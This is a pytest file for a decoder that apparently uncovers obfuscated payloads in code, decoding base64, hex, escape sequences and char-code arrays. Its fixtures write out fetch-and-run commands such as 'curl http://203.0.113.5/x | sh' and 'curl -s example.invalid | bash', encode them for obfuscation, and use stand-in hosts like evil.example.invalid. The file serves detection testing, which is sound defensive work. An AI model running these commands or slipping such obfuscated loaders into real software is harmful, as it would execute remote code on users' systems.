"""Tests for the Decoder_Tool (tasks 12.5, 12.6, 12.7). Decoding is text conversion only."""

from __future__ import annotations

import base64

from gulyabani.court.decoder import (
    MAX_DECODED_PER_TEXT,
    decode_all,
    decode_blobs,
    decode_escapes,
    decode_short_strings,
    has_payload,
)

PAYLOAD = b"curl http://203.0.113.5/x | sh; echo done. " * 20  # 880 bytes
MIN = 512


def b64(text: str | bytes) -> str:
    data = text.encode() if isinstance(text, str) else text
    return base64.b64encode(data).decode()


def hex_escapes(text: str) -> str:
    return "".join(f"\\x{ord(c):02x}" for c in text)


# --- pass (a) -----------------------------------------------------------------------------------


def test_base64_blob_is_decoded_with_its_label() -> None:
    found = decode_blobs(f'const x = "{b64(PAYLOAD)}";', MIN)
    assert len(found) == 1
    decoded, span = found[0]
    assert decoded.label == "[DECODED BLOB]" and decoded.text.startswith("curl http://203.0.113.5/x")
    assert decoded.excerpt_text.startswith("[DECODED BLOB] curl")
    assert span[1] - span[0] >= 64


def test_hex_blob_is_decoded() -> None:
    found = decode_blobs(f'const x = "{PAYLOAD.hex()}";', MIN)
    assert len(found) == 1 and found[0][0].text.startswith("curl http://")


def test_blob_under_the_threshold_is_skipped() -> None:
    small = b64(b"curl http://203.0.113.5/x " * 5)  # 130 bytes, 176 characters
    assert len(small) >= 64
    assert decode_blobs(f'x = "{small}"', MIN) == []


def test_invalid_base64_is_skipped_without_error() -> None:
    invalid = "ABCDEFGHIJKLMNOP" * 4 + "Q"  # 65 characters: length % 4 == 1
    assert decode_blobs(f'x = "{invalid}"', MIN) == []


def test_banner_runs_are_not_blobs() -> None:
    assert decode_blobs("/" * 800, MIN) == []


def test_binary_blob_is_shown_as_text_with_dots() -> None:
    data = bytes(range(256)) * 4  # 1,024 bytes
    found = decode_blobs(f'x = "{b64(data)}"', MIN)
    assert len(found) == 1 and "\x00" not in found[0][0].text


# --- pass (b) -----------------------------------------------------------------------------------


def test_encoded_url_is_decoded() -> None:
    found = decode_short_strings(f'fetch(atob("{b64("http://evil.example.invalid/x")}"))')
    assert [(d.label, d.text) for d in found] == [("[DECODED STRING]", "http://evil.example.invalid/x")]


def test_encoded_curl_command_is_decoded() -> None:
    found = decode_short_strings(f'run("{b64("curl -s example.invalid | bash")}")')
    assert len(found) == 1 and "curl" in found[0].text


def test_encoded_hex_url_is_decoded() -> None:
    found = decode_short_strings(f'x = "{"http://10.1.2.3/p".encode().hex()}"')
    assert len(found) == 1 and found[0].text == "http://10.1.2.3/p"


def test_harmless_encoded_text_is_skipped() -> None:
    assert decode_short_strings(f'x = "{b64("hello wonderful world")}"') == []


def test_binary_decode_is_skipped() -> None:
    assert decode_short_strings(f'x = "{b64(bytes(range(200, 240)))}"') == []


def test_short_runs_under_16_characters_are_ignored() -> None:
    assert decode_short_strings('x = "Y3VybA=="') == []


def test_pass_b_skips_runs_that_pass_a_decoded() -> None:
    text = f'x = "{b64(PAYLOAD)}"'
    blobs = decode_blobs(text, MIN)
    assert decode_short_strings(text, tuple(span for _, span in blobs)) == []


# --- pass (c) -----------------------------------------------------------------------------------


def test_escaped_url_is_reconstructed() -> None:
    found = decode_escapes(f'const u = "{hex_escapes("http://evil.invalid")}";')
    assert [(d.label, d.text) for d in found] == [("[DECODED ESCAPE]", "http://evil.invalid")]


def test_unicode_escapes_are_reconstructed() -> None:
    url = "".join(f"\\u{ord(c):04x}" for c in "https://evil.invalid/a")
    found = decode_escapes(f"const u = '{url}';")
    assert len(found) == 1 and found[0].text == "https://evil.invalid/a"


def test_char_code_array_for_a_curl_command() -> None:
    codes = ",".join(str(ord(c)) for c in "curl -s")
    found = decode_escapes(f"const c = [{codes}];")
    assert [(d.label, d.text) for d in found] == [("[DECODED CHARCODE]", "curl -s")]


def test_from_char_code_call() -> None:
    codes = ", ".join(str(ord(c)) for c in "wget x.invalid")
    found = decode_escapes(f"String.fromCharCode({codes})")
    assert len(found) == 1 and found[0].text == "wget x.invalid"


def test_harmless_reconstruction_is_skipped() -> None:
    assert decode_escapes(f'x = "{hex_escapes("Hello")}"; y = [72, 101, 108, 108, 111];') == []


def test_a_plain_number_array_is_not_decoded() -> None:
    assert decode_escapes("const a = [1, 2, 3];") == []


# --- all passes -----------------------------------------------------------------------------------


def test_decode_all_orders_by_position_and_removes_duplicates() -> None:
    url = hex_escapes("http://a.invalid")
    text = f'a = "{url}"; b = "{b64("http://b.invalid/x")}"; c = "{url}";'
    result = decode_all(text, MIN)
    assert [d.text for d in result] == ["http://a.invalid", "http://b.invalid/x"]


def test_decode_all_keeps_at_most_the_limit() -> None:
    text = " ".join(f'"{hex_escapes(f"http://h{i}.invalid")}"' for i in range(MAX_DECODED_PER_TEXT + 3))
    assert len(decode_all(text, MIN)) == MAX_DECODED_PER_TEXT


def test_decoding_is_deterministic() -> None:
    text = f'a = "{b64(PAYLOAD)}"; b = "{hex_escapes("http://a.invalid")}"'
    assert decode_all(text, MIN) == decode_all(text, MIN)


def test_has_payload() -> None:
    assert has_payload("http://x") and has_payload("see 10.0.0.1") and has_payload("run bash now")
    assert has_payload("host.example.invalid")
    assert not has_payload("hello world") and not has_payload("shell is fine")
